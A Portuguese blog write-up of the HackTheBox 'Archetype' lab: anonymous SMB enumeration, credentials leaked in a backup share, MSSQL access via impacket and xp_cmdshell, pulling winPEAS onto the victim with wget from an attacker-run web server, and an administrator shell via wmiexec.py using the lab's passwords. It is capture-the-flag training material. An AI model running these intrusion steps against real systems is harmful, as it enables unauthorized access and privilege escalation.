---
title: "HTB: Archetype Box"
date: 2026-11-28
description: "Depois que terminei as máquinas do Starting Point do HTB, essa foi a primeira que concluí :)"
platform: "HackTheBox"
difficulty: "Easy"
tags: ["htb", "windows", "smb", "mssql", "impacket", "xp_cmdshell", "winpeas", "privesc"]
---


## Resumo

| | |
|---|---|
| **Plataforma** | HackTheBox |
| **SO** | Windows |
| **Dificuldade** | Easy |
| **Técnicas** | Enumeração de SMB anônimo, credenciais expostas em backup, MSSQL `xp_cmdshell` (RCE), enumeração com winPEAS, credenciais de admin em texto claro, `wmiexec` |
| **Ferramentas** | nmap, smbclient, impacket (`mssqlclient.py`, `wmiexec.py`), winPEAS, python `http.server` |


## Reconhecimento

Apos fazer um scan nmap padrão descobri que havia um serviço do TCP aberto Microsoft SQL Server 2017 aberto e rodando

Listei todos os arquivos no SMB e lá a havia ADMIN$, backups, C$ e mais uns outros menos relevantes...

```
smbclient -L //server_ip -U%
```

O que mais me atraiu foi o share/backups

```
smbclient -N //server_ip/backups
```

## Acesso inicial

Após logar e dar um ls para ver oq havia no ambiente, notei que tinha um arquivo que continha a senha para o Microsoft SQL Server: M3g4c0rp123

Agora era questão de usar scripts para me autenticar no servidor

No github https://github.com/fortra/impacket/tree/master

Há varios scripts feitos para explorar vulnerabilidades em protocolos de rede, como o Microsoft SQL Server se encaixa nisso usei o script mssqlclient.py

Para usar, primeiro vá para o diretorio do script: /usr/share/doc/python3-impacket/examples

Logo após execute o script:

python3 mssqlclient.py ARCHETYPE/sql_svc:M3g4c0rp123@10.129.68.43 -windows-auth

OBS: Tudo antes dos : define o dominio/usuario e o que fica entre o : e o @ define a senha

Aqui eu conseguia usar comandos na máquina usando `xp_cmdshell "comando qualquer"`

## Escalada de privilégios

Com esse script eu estava dentro do servidor MSSQL e com acesso a máquina, agora era hora de escalar privilegios, para isso usei o winPEAS.exe

Primeiro abri um servidor web usando python: python -m http.server

Após isso peguei o winPEAS.exe da minha máquina usando `wget http://ip-do-servidor/winPEAS.exe`a partir daqui apenas rodei o script na máquina e coloquei um output em txt

No output continha a senha do administrador

Após isso loguei na máquina do administrador mas dessa vez usando outro script do diretorio impacket, o wmiexec.py já que agora eu tinha a senha do administrador do Windows e podia pegar um shell direto, sem passar pelo mssqlclient.py.

python3 wmiexec.py administrator:'MEGACORP_4dm1n!!'@10.129.69.57

Pronto, máquina ownada com privilegios de administrador, agora foi só pegar as flags e ser feliz!

## Lições aprendidas

- **Shares SMB anônimos são ouro.** Sempre teste login sem credenciais (`-N` / `-U%`) e olhe com calma cada share acessível, backups e arquivos de configuração costumam guardar senhas.
- **Credencial encontrada = teste em todo serviço.** A senha do arquivo de backup era de uma conta de serviço (`sql_svc`) que dava acesso direto ao MSSQL.
- **MSSQL com `xp_cmdshell` é RCE.** Se a conta tiver permissão, dá pra habilitar o `xp_cmdshell` e executar comandos no sistema operacional como o usuário do serviço.
- **Impacket é essencial em ambiente Windows.** `mssqlclient.py` para o SQL Server e `wmiexec.py` / `psexec.py` para obter shell com credenciais válidas.
- **Automatize a enumeração de privesc.** Subir um servidor HTTP com `python -m http.server`, baixar o winPEAS na vítima e salvar a saída em arquivo poupa muito tempo.
- **Histórico e arquivos de configuração vazam segredos.** A senha do Administrator estava em texto claro na máquina, vale sempre checar o histórico do PowerShell (`ConsoleHost_history.txt`) e arquivos de config.
- **Se um caminho trava, troque de ferramenta.** Quando um método de acesso falha, outro protocolo (WMI, SMB, WinRM) com as mesmas credenciais pode funcionar.
